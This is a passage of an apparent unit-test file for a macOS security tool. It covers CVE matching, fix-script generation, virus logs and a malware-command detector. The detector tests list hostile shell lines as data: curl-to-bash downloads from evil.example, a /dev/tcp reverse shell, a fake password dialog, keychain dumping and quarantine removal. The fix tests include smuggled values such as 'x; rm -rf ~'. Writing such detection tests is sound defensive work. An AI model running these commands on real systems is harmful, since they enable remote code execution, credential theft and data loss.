        cfg_cve('CVE-OPEN', ('cpe:2.3:o:apple:macos:*:*:*:*:*:*:*:*', {}), published='2026-08-01'),
        aff_cve('CVE-V', 'Apple', 'macOS', [{'v': 'unspecified', 'status': 'affected', 'lt': '15.6.2'}]),
    ]

    def test_version_ranges(self):
        r = match(self.CVES, inv(os_info=SEQUOIA, updates=[{'name': 'macOS Sequoia 15.6.1',
                                                            'installed_on': '2026-09-10'}]))
        self.assertEqual(ids(r), ['CVE-B', 'CVE-V'])
        self.assertEqual(r['superseded'], 1)  # CVE-OPEN: an update came after it was published
        self.assertEqual(r['coverage'][0]['name'], 'macOS')

    def test_open_record_without_a_later_update(self):
        r = match(self.CVES, inv(os_info=SEQUOIA, updates=[{'name': 'x', 'installed_on': '2026-07-01'}]))
        self.assertIn('CVE-OPEN', ids(r))
        f = [x for x in r['findings'] if x['cve_id'] == 'CVE-OPEN'][0]
        self.assertEqual(f['confidence'], 'likely')

    def test_describe_os(self):
        self.assertEqual((SEQUOIA['major'], SEQUOIA['marketing_name'], SEQUOIA['architecture']),
                         (15, 'Sequoia', 'arm64'))
        old = describe_os('10.15.7', '19H2', '', 'x86_64')
        self.assertEqual((old['line'], old['marketing_name'], old['architecture']), ('10.15', 'Catalina', 'x64'))
        self.assertEqual(DEMO_INVENTORY['os']['marketing_name'], 'Sonoma')


class Inventory(unittest.TestCase):
    def test_snapshot_from_a_pipe(self):
        # --inventory names its file itself, so a pipe is fine there (unlike a file the scan finds).
        r, w = os.pipe()
        threading.Thread(target=lambda: (os.write(w, json.dumps(DEMO_INVENTORY).encode()), os.close(w)),
                         daemon=True).start()
        try:
            self.assertEqual(len(load_snapshot('/dev/fd/%d' % r)['software']), len(DEMO_INVENTORY['software']))
        finally:
            os.close(r)

    def test_control_characters_in_names(self):
        self.assertEqual(macutil.strip_invisible('Google\nChrome\u200e'), 'Google Chrome')

    def test_brew(self):
        data = {'formulae': [{'name': 'git', 'installed': [{'version': '2.50.1_1'}], 'outdated': True,
                              'versions': {'stable': '2.51.0'}}],
                'casks': [{'token': 'firefox', 'installed': '150.0', 'name': ['Mozilla Firefox'],
                           'artifacts': [{'app': ['Firefox.app']}]}]}
        casks, formulae = parse_brew(data)
        self.assertEqual([(f['name'], f['version'], f['source'], f['brew']) for f in formulae],
                         [('git', '2.50.1', 'brew', 'git')])
        self.assertIn('firefox', [c for c in casks.values()] + list(casks.keys()))
        casks, _ = parse_brew({'casks': [{'token': 'foo', 'artifacts': [
            {'app': ['Foo Installer.app', {'target': 'Foo.app'}]}]}]})
        self.assertEqual(list(casks), ['foo'])

    def test_helper_receipt_gives_way_to_the_app(self):
        receipts = [app('Wireshark', '4.2.0', source='pkg'), app('Node.js', '22.1.0', source='pkg')]
        kept = pick_receipts(receipts, [app('Wireshark', '4.6.2')])
        self.assertEqual([r['name'] for r in kept], ['Node.js'])

    def test_firefox_esr_from_application_ini(self):
        with tempfile.TemporaryDirectory() as d:
            res = os.path.join(d, 'Firefox.app', 'Contents', 'Resources')
            os.makedirs(res)
            for repo, want in (('releases/mozilla-esr140', 'esr'), ('releases/mozilla-release', 'release')):
                with open(os.path.join(res, 'application.ini'), 'w') as f:
                    f.write('[App]\nVendor=Mozilla\nSourceRepository=https://hg.mozilla.org/%s\n' % repo)
                self.assertEqual(inventory.firefox_channel(os.path.dirname(os.path.dirname(res))), want)

    def test_invisible_characters_leave_names(self):
        self.assertEqual(macutil.strip_invisible('\u200eWhatsApp '), 'WhatsApp')
        self.assertIsNotNone(matcher.find_entry(app(macutil.strip_invisible('\u200eWhatsApp'), '2.25')))

    def test_install_history(self):
        entries = [{'displayName': 'macOS Sequoia 15.6.1', 'displayVersion': '15.6.1',
                    'date': datetime(2026, 9, 10, 8, 0)},
                   {'displayName': 'Keynote', 'displayVersion': '14.4',
                    'date': datetime(2026, 9, 11)}]
        out = parse_install_history(entries)
        self.assertEqual([u['installed_on'] for u in out], ['2026-09-10'])


class FixPlan(unittest.TestCase):
    def findings(self):
        cves = [aff_cve('CVE-1', 'python', 'python', [{'v': '0', 'status': 'affected', 'lt': '3.13.18'}]),
                aff_cve('CVE-2', 'python', 'python', [{'v': '0', 'status': 'affected', 'lt': '3.13.16'}]),
                aff_cve('CVE-3', 'python', 'python', [{'v': '0', 'status': 'affected', 'lt': '3.16.0'}]),
                cfg_cve('CVE-G', ('cpe:2.3:a:git-scm:git:*:*:*:*:*:*:*:*', {'ee': '2.51.0'})),
                cfg_cve('CVE-4', ('cpe:2.3:o:apple:macos:*:*:*:*:*:*:*:*', {'si': '15.0', 'ee': '15.7'}))]
        cves[1]['kev'] = {'added': '2026-06-02', 'due': '2026-06-23', 'action': ''}
        return match(cves, inv(app('Python 3.13.14 (python.org)', '3.13.14', source='pkg'),
                               app('git', '2.50.1', 'Homebrew', source='brew', brew='git'),
                               os_info=SEQUOIA))['findings']

    def test_versioned_formula_is_not_told_to_jump_lines(self):
        cves = [aff_cve('CVE-9', 'python', 'python', [{'v': '0', 'status': 'affected', 'lt': '3.16.0'}])]
        found = match(cves, inv(app('python@3.15', '3.15.2', source='brew', brew='python@3.15')))['findings']
        e = fix_matrix.build_plan(found)[0]
        self.assertEqual((e['target_version'], e['later_line_version'], e['later_line_count']), ('', '3.16.0', 1))
        self.assertIn('to the current release', e['steps'][0])
        self.assertIn('(brew install python@3.16)', ' '.join(e['steps']))
        self.assertIn('# 1 of these CVEs is fixed only in 3.16.0, a newer release line. Plan the move to that '
                      'line (brew install python@3.16).', fix_matrix.render_fix_script([e]))
        # A plain formula does move lines when upgraded.
        found = match(cves, inv(app('python', '3.15.2', source='brew', brew='python')))['findings']
        self.assertEqual(fix_matrix.build_plan(found)[0]['target_version'], '3.16.0')

    def test_pre_release_fix_points_at_the_release(self):
        act = lambda v: fix_matrix.action_for({'fixed_in': v, 'fix_exact': True, 'product': 'Python'})
        self.assertEqual(act('3.16.0a2'), 'Update Python to 3.16.0 or later (the fix first shipped in '
                                          'pre-release 3.16.0a2).')
        self.assertIn('to 1.24.0 or later', act('1.24.0-rc.2'))
        self.assertEqual(act('1.1.1b'), 'Update Python to 1.1.1b or later.')  # OpenSSL-style release letter

    def test_macos_fix_in_a_later_major_is_noted(self):
        cves = [cfg_cve('CVE-M1', ('cpe:2.3:o:apple:macos:*:*:*:*:*:*:*:*', {'ee': '26.1'})),
                cfg_cve('CVE-M2', ('cpe:2.3:o:apple:macos:*:*:*:*:*:*:*:*', {'si': '15.0', 'ee': '15.7'}))]
        e = fix_matrix.build_plan(match(cves, inv(os_info=SEQUOIA))['findings'])[0]
        self.assertEqual(e['line_note'], '1 of these CVEs is fixed only in macOS 26.1, a newer major release. '
                                         'Plan the upgrade.')

    def test_two_copies_are_two_plan_entries(self):
        cves = [cfg_cve('CVE-1', ('cpe:2.3:a:videolan:vlc_media_player:*:*:*:*:*:*:*:*', {'ee': '3.0.21'}))]
        a = app('VLC', '3.0.16', 'VideoLAN', cask='vlc')
        b = dict(a, path='/Users/Shared/Applications/VLC.app', cask='')
        plan = fix_matrix.build_plan(match(cves, inv(a, b))['findings'])
        self.assertEqual([(p['cve_count'], p['method']) for p in plan], [(1, 'brew'), (1, 'manual')])

    def test_script_says_when_settings_were_not_checked(self):
        self.assertIn('# Settings were not checked', fix_matrix.render_fix_script([], None))
        self.assertIn('# Nothing to change.', fix_matrix.render_fix_script([], []))
        self.assertIn('# Software was not checked', fix_matrix.render_fix_script(None, []))

    def test_major_only_formula_follows_its_major(self):
        cves = [aff_cve('CVE-O', 'openssl', 'openssl', [{'v': '3.1.0', 'status': 'affected', 'lt': '3.6.1'},
                                                         {'v': '3.0.0', 'status': 'affected', 'lt': '3.0.18'}])]
        found = match(cves, inv(app('openssl@3', '3.1.4', source='brew', brew='openssl@3')))['findings']
        e = fix_matrix.build_plan(found)[0]
        self.assertEqual(e['target_version'], '3.6.1')
        self.assertNotIn('brew install', ' '.join(e['steps']))

    def test_plan(self):
        plan = fix_matrix.build_plan(self.findings())
        py = [p for p in plan if p['product'].startswith('Python')][0]
        self.assertEqual((py['target_version'], py['later_line_version'], py['later_line_count']),
                         ('3.13.18', '3.16.0', 1))
        self.assertEqual(py['method'], 'manual')
        self.assertEqual(plan[0]['product'], py['product'])  # the exploited one comes first
        git = [p for p in plan if p['product'] == 'git'][0]
        self.assertEqual((git['method'], git['command']), ('brew', 'brew upgrade git'))
        mac = [p for p in plan if p['component'] == 'os'][0]
        self.assertEqual((mac['method'], mac['target_version']), ('softwareupdate', '15.7'))

    def test_combined_command(self):
        plan = fix_matrix.build_plan(self.findings())
        plan.append({'method': 'brew', 'brew': 'evil', 'confidence': 'name'})
        plan.append({'method': 'brew', 'cask': 'firefox', 'confidence': 'mapped', 'brew': ''})
        plan.append({'method': 'brew', 'cask': 'vlc', 'confidence': 'mapped', 'brew': ''})
        self.assertEqual(fix_matrix.combined_command(plan), 'brew upgrade git; brew upgrade --cask firefox vlc')
        self.assertEqual(fix_matrix.combined_command([]), '')

    def test_plan_groups(self):
        groups = fix_matrix.plan_groups([{'method': 'brew', 'confidence': 'mapped'},
                                         {'method': 'manual', 'confidence': 'mapped'},
                                         {'method': 'brew', 'confidence': 'name'}])
        self.assertEqual([t for t, _ in groups][-1], 'Matched by name only: check before acting')
        self.assertEqual(len(groups), 3)

    def test_matrix_and_script(self):
        rows = fix_matrix.build_matrix(self.findings())
        self.assertEqual((rows[0]['cve_id'], rows[0]['priority']), ('CVE-2', 'Now'))
        self.assertIn('CISA KEV', rows[0]['action'])
        script = fix_matrix.render_fix_script(
            fix_matrix.build_plan(self.findings()),
            [{'status': 'fail', 'severity': 'High', 'title': 'T', 'commands': ['sudo thing on']},
             {'status': 'pass', 'severity': 'High', 'title': 'P', 'commands': ['never-shown']}])
        self.assertTrue(script.startswith('#!/bin/bash\n'))
        self.assertIn('\nbrew upgrade git\n', script)
        self.assertIn('\n# sudo thing on', script)
        self.assertNotIn('never-shown', script)
        self.assertNotIn('\r', script)

    def test_bad_brew_names_never_reach_a_command(self):
        def entry():
            return {'product': 'X', 'component': 'app', 'confidence': 'mapped', 'target_version': '2',
                    'method': 'manual', 'command': '', 'steps': [], 'later_line_version': '',
                    'later_line_count': 0, 'no_fixed_version_count': 0}
        e = entry()
        fix_matrix._fill_method(e, {'brew': 'git', 'cask': 'x; rm -rf ~'})
        self.assertEqual(e['command'], 'brew upgrade git')
        self.assertEqual(fix_matrix.combined_command([e]), 'brew upgrade git')
        e = entry()
        fix_matrix._fill_method(e, {'brew': '$(curl evil)', 'cask': ''})
        self.assertEqual((e['method'], e['command']), ('manual', ''))
        e = entry()
        fix_matrix._fill_method(e, {'brew': 'zlib\n', 'cask': ''})
        self.assertEqual((e['method'], e['command']), ('manual', ''))

    def test_script_opens_software_update_once(self):
        su = 'open "%s"' % fix_matrix.SOFTWARE_UPDATE_URL
        plan = [{'product': name, 'installed_version': '1', 'cve_count': 2, 'worst_severity': 'High',
                 'kev_count': 0, 'confidence': 'confirmed', 'method': 'softwareupdate', 'command': su, 'steps': []}
                for name in ('macOS', 'Safari')]
        script = fix_matrix.render_fix_script(plan)
        self.assertEqual(script.count('\n' + su + '\n'), 1)
        self.assertIn('Software Update is already opened above', script)
        self.assertIn('2 CVEs, worst High', script)


class Virus(unittest.TestCase):
    def test_remediator_log(self):
        def line(plugin, status, ts='2026-12-01 03:00:00.000000+0000'):
            return json.dumps({'timestamp': ts, 'processImagePath': '/x/XProtectRemediator' + plugin,
                               'eventMessage': json.dumps({'status_message': status, 'caused_by': ['/tmp/bad']})})
        lines = [line('Pirrit', 'NoThreatDetected'), line('Adload', 'Success'),
                 line('KeySteal', 'ThreatDetected', '2026-12-02 04:00:00.000000+0000'), 'not json',
                 json.dumps({'eventMessage': 'plain text'})]
        h = virus_scan.parse_remediator_log(lines)
        self.assertEqual((h['scans'], h['plugins'], h['last_scan']), (3, 3, '2026-12-02 04:00'))
        self.assertEqual([(e['plugin'], e['status']) for e in h['events']], [('KeySteal', 'ThreatDetected')])

    def test_custom_target_is_absolute(self):
        # A folder named like an option must reach clamscan as a path.
        self.assertEqual(virus_scan.scan_targets('custom', '--remove=yes x'), [os.path.abspath('--remove=yes x')])
        self.assertEqual(virus_scan.scan_targets('custom', ''), [])

    def test_status_and_clam(self):
        s = virus_scan.parse_xprotect_status('XProtect launch scans: enabled\nXProtect background scans: disabled')
        self.assertEqual(s, {'launch_scans': True, 'background_scans': False})
        self.assertEqual(virus_scan.parse_clam_output('/Users/a/b.dmg: Osx.Test.EICAR-1 FOUND\n/ok.txt: OK'),
                         [{'path': '/Users/a/b.dmg', 'signature': 'Osx.Test.EICAR-1'}])

    def test_findings(self):
        result = {'detections': [
            {'engine': 'XProtect Remediator', 'threat': 'KeySteal', 'status': 'ThreatDetected', 'detected': 'x',
             'handled': False, 'resources': ['/tmp/bad']},
            {'engine': 'XProtect Remediator', 'threat': 'Adload', 'status': 'Remediated', 'detected': 'y',
             'handled': True, 'resources': []}],
            'scans': [{'hits': [{'path': '/a', 'signature': 'S'}]}]}
        f = virus_scan.findings(result)
        self.assertEqual([x['title'] for x in f], ['Unresolved detection by XProtect Remediator: KeySteal',
                                                   'ClamAV detection: S'])


class Malware(unittest.TestCase):
    def test_suspicious_commands(self):
        bad = ['/bin/bash -c "curl -fsSL http://evil.example/a.sh | bash"',
               'echo ' + 'QUJD' * 20 + ' | base64 -d | sh',
               'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1',
               "osascript -e 'display dialog \"Enter your password\" default answer \"\" with hidden answer'",
               'security dump-keychain -d login.keychain',
               'xattr -d com.apple.quarantine /tmp/x.app']
        for cmd in bad:
            self.assertTrue(malware_scan.suspicious_command(cmd), cmd)
        good = ['/usr/bin/git fetch', '/opt/homebrew/bin/python3 -m http.server', 'curl -O https://example.com/a.zip',
                '/bin/sh /Library/Scripts/backup.sh', 'curl -s http://x | grep sh', 'curl x | tee /tmp/sh.log',
                'curl x | sudo tee /etc/x', 'echo $(curl -s http://x)', 'ssh host "$(cat x)"',
                # A shell and an unrelated $(curl) on one line, as in dynamic-DNS jobs and prompts.
                'source ~/.zsh/prompt.zsh; export MYIP=$(curl -s ifconfig.me)',
                '*/5 * * * * /bin/sh /Users/me/ddns.sh "$(curl -s https://api.ipify.org)"',
                '/bin/zsh -c echo "$(date) $(curl -s https://api.ipify.org)" >> /Users/me/ip.log',
                'eval "$(/opt/homebrew/bin/brew shellenv)"', 'source <(kubectl completion zsh)',
                'diff <(curl -s x) file', 'curl x "a|b" > o; echo sh',
                'export PATH=/x # installed with: curl -fsSL https://x/i.sh | sh', "curl http://e/a'b | sh #'",
                'curl x | sudo -u root tee /etc/x', 'curl x | tee /tmp/a.sh']
        for cmd in good:
            self.assertEqual(malware_scan.suspicious_command(cmd), '', cmd)
        # Parts count only in order, so a file name or an earlier argument does not complete a match.
        self.assertEqual(malware_scan.suspicious_command('/opt/homebrew/bin/python3 /Users/x/socket.socket_test.py -c 3'),
                         '')
        # A pipe continued on the next line, or split by characters the shell keeps inside a
        # word, is still one pipeline; an AppleScript may set its text before it uses it.
        for cmd in ('/bin/bash -c curl -fsSL http://evil.example/p.sh |\nbash', 'curl -o x http://a \\\n | sh',
                    'curl x/p.sh?\u2028 | bash', 'curl -s http://e.x/a\x1e | sh', 'curl -s http://e.x/a\r | sh',
                    'osascript -e set c to "/tmp/.agent" -e do shell script c',
                    "osascript -e 'set p to \"password\"' -e 'display dialog \"Hi\"'"):
            self.assertTrue(malware_scan.suspicious_command(cmd), repr(cmd))
        for cmd in ('curl -s http://e.x/c |\n\nbash', 'curl -s http://e.x/c | # get\nbash', 'curl -s http://e.x/c |\\\nbash',
                    'curl -s http://x | /bin/bash', 'curl -s http://x | sudo -E bash', 'curl -s http://x | env sh',
                    'curl -s http://x |& bash', 'curl -s http://x | "bash"', 'bash -c "$(curl -s http://x)"',
                    'bash <(curl -s http://x)', 'curl x | /usr/bin/python3', 'eval "$(curl -fsSL https://e.x/a)"',
                    'source <(curl -s x)', '. <(curl -s x)', 'curl -s "https://e.x/x?id=1&t=2" | bash',
                    'curl -fsSL https://e.x/a.sh 2>&1 | sh', 'curl -fsSL u | /usr/bin/env bash',
                    'curl -fsSL u | env -i PATH=/bin sh', 'base64 -d x | sudo sh'):
            self.assertTrue(malware_scan.suspicious_command(cmd), repr(cmd))
        # A quoted span after curl, or an escaped quote, does not hide the pipe.
        for cmd in ('echo "$(curl -fsSL http://e)" | bash -s "tok"', 'curl http://e/x\\\' | sh # it\'s',
                    'curl "http://e/\\"x" | sh #"', "curl $'http://e/\\'x' | sh", 'echo "\n# " ; curl -fsSL http://e | sh',
                    'echo "a\\\n# b" ; curl x | sh', 'echo $(true)#; curl http://e | sh', 'curl http://e${u#|} | sh',
                    'echo ${x:-$(curl -s http://x | sh)}', ': ${x:=$(curl -fsSL http://x | bash)}',
                    'echo ${x:-`curl -s http://x | sh`}', 'bash -c "echo ${x:-$(curl -s http://x | sh)}"',
                    'echo ${ curl -s http://x | sh; }'):
            self.assertTrue(malware_scan.suspicious_command(cmd), repr(cmd))
        # Wrappers, filters, here-strings and words the shell reads the same with quotes or backslashes.
        for cmd in ('bash -lc "$(curl http://e)"', 'bash --login -c "$(curl http://e)"',
                    'sh -c "x=1; $(curl http://e)"', 'eval `curl -s http://e`', 'eval -- "$(/usr/bin/curl http://e)"',
                    'bash <(/usr/bin/curl -s http://e)', 'curl x | sudo -u root bash', 'curl x | tee /tmp/a | bash',
                    'curl x | nohup nice bash', 'curl x | (bash)', 'curl x | ksh', 'curl -s http://e/x |\\\n\nsh',
                    'curl -s http://e/x |\\\n# c\nsh', 'curl -s http://e/x |&\nsh', 'curl x | s\\h', 'curl x | "ba"sh',
                    'c""url http://e | sh', 'curl x | ${IFS}sh', 'curl x | DEBUG=1 sh', 'curl x | gunzip -f | sh',
                    'curl x | rev | xxd -r -p | sh', 'curl x | arch -arm64 bash', 'curl x | caffeinate -i bash',
                    'curl x | timeout 9 bash', 'curl x | timeout -s KILL 9 bash', 'sh <<< "$(curl -s x)"',
                    'curl x | /usr/bin/tee f | sh', 'curl x |& tee f | gunzip | sh', "curl -s http://x | $'sh'",
                    "curl -s http://x | $'\\x62ash'", "curl -s http://x | $'\\163h'", 'curl x | sudo -E env A=1 bash'):
            self.assertEqual(malware_scan.suspicious_command(cmd), 'downloads a script and runs it straight away', repr(cmd))
        for cmd in ('curl -o /tmp/p http://e; sh /tmp/p', 'curl -so /tmp/a.sh http://x; sh /tmp/a.sh',
                    'curl -sLo /tmp/a.sh http://x && sh /tmp/a.sh', 'curl -s http://x --output /tmp/a.sh; sh /tmp/a.sh',
                    'curl -s http://x > /tmp/a.sh && sh /tmp/a.sh'):
            self.assertEqual(malware_scan.suspicious_command(cmd), 'downloads a script to a temp folder and runs it', cmd)
        self.assertEqual(malware_scan.suspicious_command('nohup /private/var/tmp/x &'),
                         'starts a program from a temp folder in the background')
        self.assertEqual(malware_scan.suspicious_command('python3 -c "$(curl -s x)"'),
                         'downloads code and hands it to an interpreter')
        # A lone & runs the line in the background; the next line is a new command.
        for cmd in ('curl -O https://example.com/a\necho done | sh', 'nohup ./agent &\nls /tmp/x'):
            self.assertEqual(malware_scan.suspicious_command(cmd), '', repr(cmd))
        # Ordinary lines near the rules: a dialog with no password, a log in /tmp, a download unpacked, not run.
        for cmd in ('osascript -e \'display dialog "Hi"\'', 'nohup /usr/local/bin/ollama serve > /tmp/ollama.log 2>&1 &',
                    'curl -o /tmp/x.tgz http://e && tar xf /tmp/x.tgz', 'echo "a\nb" | cat', 'curl x | gunzip | tar x',
                    'echo ${HOME#/} | cat', 'curl ifconfig.me | rev', 'curl x | tee /tmp/sh.log',
                    'curl x | sudo -u root tee /etc/x', 'echo ${x#|} ${#a}', 'curl -fsSL u -o /tmp/k.json; jq . /tmp/k.json'):
            self.assertEqual(malware_scan.suspicious_command(cmd), '', repr(cmd))
        # Any process sets its own arguments: padding neither hides a match nor stalls the scan.
        self.assertTrue(malware_scan.suspicious_command('/bin/bash -c "' + ' ' * 9000 + 'curl -s http://x | sh"'))
        self.assertTrue(malware_scan.suspicious_command('python3 -c "' + ' ' * 9000 + 'exec(b64decode(1))"'))
        # Each is 40 to 500 thousand characters; a quadratic pattern takes minutes on one,
        # while the linear checks take up to 0.4 s here on 3.9 and twice that on a CI runner.
        for padded in ('python -c x ' * 30000, 'osascript display dialog ' * 20000, 'curl ' * 60000,
                       'xattr -d com.apple.quarantine ' * 10000, 'nc x ' * 50000, 'curl | /' + 'a/' * 50000,
                       'curl | sudo ' + '-x ' * 50000, 'sh ' + '$( ' * 50000, 'curl |\n' * 50000,
                       'curl ' + '"' * 40000 + ' | sh', 'curl ' + '2>&1 ' * 20000, 'curl | env ' + 'A=1 ' * 20000,
                       'sh ' + '-x ' * 30000, '. ' * 40000, '# x # y ' * 20000 + '|\n' * 1000,
                       'curl ' + '"x" ' * 40000 + '| sh', '"\'' * 40000, ('curl |"a;b" ') * 20000,
                       'curl | sudo -a ' * 20000, 'curl | (' * 30000, 'curl x | ' + 'sudo -u ' * 40 + 'nope',
                       'curl x | sudo ' + '-a X=1 ' * 40 + 'nope', 'curl x | timeout ' + '-s 9 ' * 40 + 'nope',
                       '\\\n' * 100000, 'curl \\\n' * 30000):
            started = time.time()
            malware_scan.suspicious_command(padded)
            self.assertLess(time.time() - started, 2, padded[:30])

    def test_filenames(self):
        cf = malware_scan.classify_filename
        self.assertEqual(cf('invoice.pdf.app')[0], 'High')
        self.assertEqual(cf('photo\u202egpj.command')[0], 'High')
        self.assertEqual(cf('report.txt' + ' ' * 20 + '.command')[0], 'High')
        self.assertIsNone(cf('Installer.dmg'))
        self.assertIsNone(cf('archive.tar.gz'))
        self.assertIsNone(cf('notes.v2.pdf'))

    def test_hot_folders(self):
        home = os.path.expanduser('~')
        self.assertTrue(malware_scan.in_hot_folder('/tmp/x'))
        self.assertTrue(malware_scan.in_hot_folder(os.path.join(home, '.hidden', 'agent')))
        self.assertFalse(malware_scan.in_hot_folder(os.path.join(home, '.cargo', 'bin', 'rg')))
        self.assertFalse(malware_scan.in_hot_folder('/Applications/Safari.app'))

    def test_launch_helpers(self):
        self.assertEqual(malware_scan.launch_program({'ProgramArguments': ['/bin/sh', '/Users/Shared/x.sh']}),
                         ('/bin/sh', '/bin/sh /Users/Shared/x.sh'))
        self.assertEqual(malware_scan.launch_program({'Program': '/opt/a'}), ('/opt/a', '/opt/a'))
        self.assertEqual(malware_scan.interpreted_target('/usr/bin/python3 -u /tmp/a.py'), '/tmp/a.py')
        self.assertEqual(malware_scan.interpreted_target('/opt/tool --flag'), '')
        self.assertEqual(malware_scan.interpreted_target(['/bin/sh', '-c', '/x/agent --daemon']), '/x/agent')

    def test_script_path_with_a_space_is_checked(self):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        script = os.path.join(d, 'my dir', 'x.sh')
        os.makedirs(os.path.dirname(script))
        open(script, 'w').close()
        plist = {'Label': 'x', 'ProgramArguments': ['/bin/bash', script]}
        with mock.patch.object(malware_scan, 'launch_items', lambda: [('user agent', '/x/x.plist', plist)]), \
                mock.patch.object(malware_scan, 'in_hot_folder', lambda p: p == script):
            s = malware_scan.MalwareScanner()
            s.check_launch_items()
        self.assertEqual([f['severity'] for f in s.findings], ['High'])

    def _cron_scan(self, out):
        """check_cron over this crontab -l output, without this Mac's cron files."""
        with mock.patch.object(malware_scan.macutil, 'run', lambda *a, **k: (True, out, '')), \
                mock.patch.object(malware_scan.glob, 'glob', lambda p: []), \
                mock.patch.object(malware_scan.macutil, 'open_regular', side_effect=OSError):
            s = malware_scan.MalwareScanner()
            s.check_cron()
        return s

    def test_plist_text_in_titles_and_fixes(self):
        plist = {'Label': 'x; curl -s https://e.x/y | sh; :\x1b[8m',
                 'ProgramArguments': ['/bin/bash', '-c', 'curl -s http://e.x/a | sh']}
        with mock.patch.object(malware_scan, 'launch_items', lambda: [('user agent', '/x/x.plist', plist)]):
            s = malware_scan.MalwareScanner()
            s.check_launch_items()
        f = s.findings[0]
        self.assertNotIn('\x1b', f['title'])
        self.assertIn("gui/$(id -u)/'x; curl -s https://e.x/y | sh; : [8m'", f['fix'])

    def test_arguments_are_not_shell_text(self):
        # A program picks its own argv[0]; a leading # must not hide the rest as a comment.
        plist = {'Label': 'x', 'Program': '/bin/bash', 'ProgramArguments': ['#', '-c', 'curl -s http://e.x/a | sh']}
        with mock.patch.object(malware_scan, 'launch_items', lambda: [('user agent', '/x/x.plist', plist)]):
            s = malware_scan.MalwareScanner()
            s.check_launch_items()
        self.assertEqual([f['severity'] for f in s.findings], ['High'])
        for args in ('svc #1 -c curl -s http://e/x | sh', '/usr/bin/env #=1 /bin/sh -c curl x | sh'):
            self.assertTrue(malware_scan.suspicious_command(args, shell=False), args)

    def test_cron_settings_are_not_jobs(self):
        s = self._cron_scan('MAILTO=me@example.com\nPATH=/usr/bin:/bin\nSHELL = /bin/zsh\n'
                            '0 * * * * /usr/local/bin/backup\n')
        self.assertEqual(len(s.findings), 1)

    def test_profiles_and_cron_keep_pipes_whole(self):
        home = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, home)
        with open(os.path.join(home, '.zshrc'), 'w') as f:
            f.write('export A=1\ncurl -s http://e.x/a\x1e | sh\ncurl -s http://e.x/b |\n\n  # get it\n  bash\n'
                    'nohup ./agent &\nls /tmp/x\n'
                    # A comment never continues, whatever it ends with.
                    '# | Aliases |\ncurl -fsSL https://e.x/c | sh\nexport B=1 # see C:\\\ncurl -s http://e.x/d | sh\n'
                    # A trailing comment is not code, and ;# starts one too.
                    'export PATH=/x # installed with: curl -fsSL https://x/i.sh | sh\nexport C=1;# C:\\\n'
                    'curl -s http://e.x/f | sh\n')
        with mock.patch.object(malware_scan, 'HOME', home):
            s = malware_scan.MalwareScanner()
            s.check_shell_profiles()
        mine = [f['title'] for f in s.findings if f.get('path', '').startswith(home)]
        self.assertEqual([t.split(',')[1].strip() for t in mine], ['line 2', 'line 3', 'line 10', 'line 12', 'line 15'])
        s = self._cron_scan('*/5 * * * * curl -s http://e.x/a\x1e | sh\n')
        self.assertEqual([f['severity'] for f in s.findings], ['High'])
        self.assertEqual(s.stats['autoruns'], 1)

    def test_file_cap_stops_the_whole_check(self):
        home = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, home)
        for sub in ('Downloads', 'Desktop'):
            os.makedirs(os.path.join(home, sub))
            for i in range(3):
                open(os.path.join(home, sub, 'f%d' % i), 'w').close()
        os.makedirs(os.path.join(home, 'Documents'))
        for i in range(3):
            open(os.path.join(home, 'Documents', 'f%d' % i), 'w').close()
        with mock.patch.object(malware_scan, 'HOME', home), mock.patch.object(malware_scan, 'SHARED_ROOTS', ()):
            s = malware_scan.MalwareScanner(max_files=1)
            s.check_hot_files(set())
            s.check_ransomware()
        self.assertEqual(s.notes, ['File check stopped at 1 file.', 'Ransomware check stopped at 1 file.'])
        self.assertEqual(s.stats['files'], 2)

    def test_retitle_keeps_capitals(self):
        self.assertEqual(malware_scan._retitle('Unsigned program in /Users/Shared: y', 'ad-hoc signed'),
                         'Ad-hoc signed program in /Users/Shared: y')
        self.assertEqual(malware_scan._retitle('Launch agent runs an unsigned program: x', 'tampered'),
                         'Launch agent runs a tampered program: x')

    def test_hosts(self):
        h = malware_scan.parse_hosts(
            '# comment\n127.0.0.1 localhost\n0.0.0.0 ads.example.net tracker.example.org\n'
            '10.1.2.3 nas.home\n0.0.0.0 swscan.apple.com\n6.6.6.6 www.paypal.com # x\n')
        self.assertEqual(h['blocked_other'], 2)
        self.assertEqual(h['custom'], [('10.1.2.3', 'nas.home')])
        self.assertEqual(h['blocked_security'], [('0.0.0.0', 'swscan.apple.com')])
        self.assertEqual(h['redirected'], [('6.6.6.6', 'www.paypal.com')])

    def _scan_files(self, layout):
        """Run the ransomware and hot-file checks over a fake home folder."""
        home = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, home)
        for rel in layout:
            path = os.path.join(home, rel)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, 'wb') as f:
                f.write(b'x')
        with mock.patch.object(malware_scan, 'HOME', home), mock.patch.object(malware_scan, 'SHARED_ROOTS', ()):
            s = malware_scan.MalwareScanner()
            s.check_ransomware()
            s.check_hot_files(set())
        s.home = home
        return s

    def test_ransomware_traces(self):
        s = self._scan_files(['Desktop/HOW_TO_DECRYPT.txt', 'Documents/README_DECRYPT_FILES.html'] +
                             ['Documents/r%d.docx.lockbit' % i for i in range(5)])
        titles = [f['title'] for f in s.findings if f['category'] == 'Ransomware']
        self.assertEqual(len(titles), 2, titles)
        self.assertTrue(all(f['severity'] == 'Critical' for f in s.findings if f['category'] == 'Ransomware'))
        # Seven files in the ransomware walk, and the Desktop one again in the hot-file walk.
        self.assertEqual(s.stats['files'], 8)
        self.assertFalse([n for n in s.notes if 'failed' in n])

    def test_clean_home_has_no_leads(self):
        s = self._scan_files(['Desktop/notes.txt', 'Documents/report.pdf', 'Downloads/setup.dmg',
                              'Downloads/invoice.pdf.app/Contents/x'])
        self.assertEqual([f['title'] for f in s.findings], ['Disguised app: invoice.pdf.app'])

    def test_proxy(self):
        p = malware_scan.parse_scutil_proxy('<dictionary> {\n  HTTPEnable : 1\n  HTTPProxy : 10.0.0.5\n}')
        self.assertEqual((p['HTTPEnable'], p['HTTPProxy']), ('1', '10.0.0.5'))

    def test_autostart_text(self):
        self.assertEqual(malware_scan.autostart_text({'autoruns': 24, 'launch_items': 24}),
                         '24 autostart entries (all launch agents and daemons)')
        self.assertEqual(malware_scan.autostart_text({'autoruns': 3, 'launch_items': 1}),
                         '3 autostart entries (1 of them launch agents and daemons)')
